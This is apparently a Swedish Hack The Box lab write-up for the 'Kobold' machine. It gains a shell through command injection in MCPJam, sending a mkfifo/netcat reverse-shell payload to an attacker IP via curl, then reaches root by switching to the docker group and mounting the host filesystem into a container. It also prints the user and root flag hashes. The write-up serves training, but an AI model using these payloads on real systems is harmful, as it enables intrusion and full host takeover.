---
title: Kobold
lang: sv
section: writeups
summary: RCE in MCPJam, then root through the docker group.
event: Linux, easy
discipline: Hack The Box
---

## Rekognosering (Enumeration)

### Nmap-skanning
Inledande skanning identifierade öppna portar på målsystemet:

![Nmap-skanning av Kobold](/assets/img/htb-kobold/01.png)

### Webbenumeration 
Genom `gobuster` hittades underdomänen `mcp.kobold.htb`. En statisk webbplats undersöktes där e-postadressen `admin@kobold.htb` hittades. Enumeration mot `kobold.htb` gav ingenting.

På en specifik Golang-port (`3552`) hittades en annan applikation:

* **URL:** http://10.129.32.120:3552/login
* **Applikation:** Arcane App (Version 1.13)
* **Teknologi:** SvelteKit (identifierat via Wappalyzer)

## Initial Access (Foothold)

Under inställningarna på `https://mcp.kobold.htb` identifierades komponenten **MCPJam Version: v1.4.2**. Denna version är sårbar för Remote Code Execution (RCE) via sårbarheten **CVE-2026-23744**.

### Sårbarhetsanalys (PoC)
Sårbarheten tillåter Command Injection eftersom applikationen blint skickar med parametrar till systemshellet via funktioner som `spawn()`.

**En Windows-baserad Proof of Concept (PoC) hittades online:**

```bash
curl http://10.97.58 --header "Content-Type: application/json" --data "{\"serverConfig\":{\"command\":\"cmd.exe\",\"args\":[\"/c\", \"calc\"],\"env\":{}},\"serverId\":\"mytest\"}"
```

Genom att testa endpoints mot vår egen maskin kunde vi bekräfta kommunikationen:

```bash
curl -k -X POST https://mcp.kobold.htb/api/mcp/connect \
-H "Content-Type: application/json" \
-d '{
"serverId": "test",
"serverConfig": {
"url": "http://10.10.15.16:9001/mcp"
}
}'
```

### Exploatering (Reverse Shell)
Genom att anpassa argumenten för en Linux-miljö (använda `/bin/bash` med flaggan `-c`) kunde en reverse shell-nyttolast levereras direkt via JSON-strukturen.

Starta en lokal lyssnare: 

```bash
nc -lvnp 9002
```

Skicka exploat mot API-ändpunkten:

```bash
curl -k -X POST https://mcp.kobold.htb/api/mcp/connect \
-H "Content-Type: application/json" \
-d '{
"serverId": "mytest",
"serverConfig": {
"command": "/bin/bash",
"args": [
"-c",
"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.15.16 9002 >/tmp/f"
],
"env": {}
}
}'
```

Anslutningen togs emot på port 9002. Skalet uppgraderades: 

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

I hemkatalogerna identifierades användarna `ben` och `alice`. I `ben`s hemkatalog hittades den första flaggan:

**User flag:** `f4c195dcfdeb5c40b8daa1b128194293`

## Lokal Enumeration

För att eskalera rättigheter undersöktes interna processer och nätverksanslutningar med `ss -tulpn` och `ps aux`:

![Lyssnande portar enligt ss](/assets/img/htb-kobold/02.png)

![docker-proxy på port 8080](/assets/img/htb-kobold/03.png)

Genom denna enumeration upptäcktes en PrivateBin-instans som kördes internt på port `8080` via en Docker-container ägd av root. Användaren `ben` konstaterades tillhöra gruppen `operator`.

![Filer som ägs av gruppen operator](/assets/img/htb-kobold/04.png)

## Privilege Escalation (Root)

### Logiken bakom gshadow-sårbarheten
Vid granskning av filen `/etc/gshadow` upptäcktes en kritisk felkonfiguration: användaren `ben` var satt som **Group Administrator** för gruppen `docker`. I Linux innebär detta att användaren har administrativ rätt att temporärt byta sin primära grupp till `docker` via kommandot `newgrp`, trots att användaren inte står med i den ordinarie medlemslistan i `/etc/group`.

### Escape via Docker
Genom att utnyttja gruppadministratörsrättigheterna växlades gruppen till `docker`:

```bash
newgrp docker
```

Verifiering av tillgängliga Docker-bilder gjordes:

```bash
docker image ls
```

Bland bilderna hittades `mysql`. 

Eftersom Docker-demonen (`dockerd`) körs som root i bakgrunden på värdsystemet, har den tillgång till hela filsystemet. Vi kan därmed be demonen att starta en container och mappa upp värdsystemets rotkatalog (`/`) till en valfri katalog inuti containern (`/mnt/host`).

Kommando för exekvering: 

```bash
docker run -it --rm -v /:/mnt/host mysql chroot /mnt/host /bin/bash
```

### Teknisk förklaring av Root-accessen
Genom flaggan `-v /:/mnt/host` containeriseras värdmaskinens filsystem inuti Docker-miljön. Kommandot `chroot /mnt/host /bin/bash` ändrar sedan containerns virtuella rotkatalog till att peka på denna mappning. 

Rent tekniskt lämnar vi aldrig Docker-containern; processen körs fortfarande isolerad inuti ett Docker-namespace. Men eftersom vi tittar på den speglade hårddisken med de root-rättigheter som Docker-demonen tillhandahåller, har vi full läs- och skrivbehörighet över hela Kobold-maskinen.

![Root-flaggan](/assets/img/htb-kobold/05.png)

**Root flag:** `02ca4da3e53856bb1be99bb49fbf3f1d`
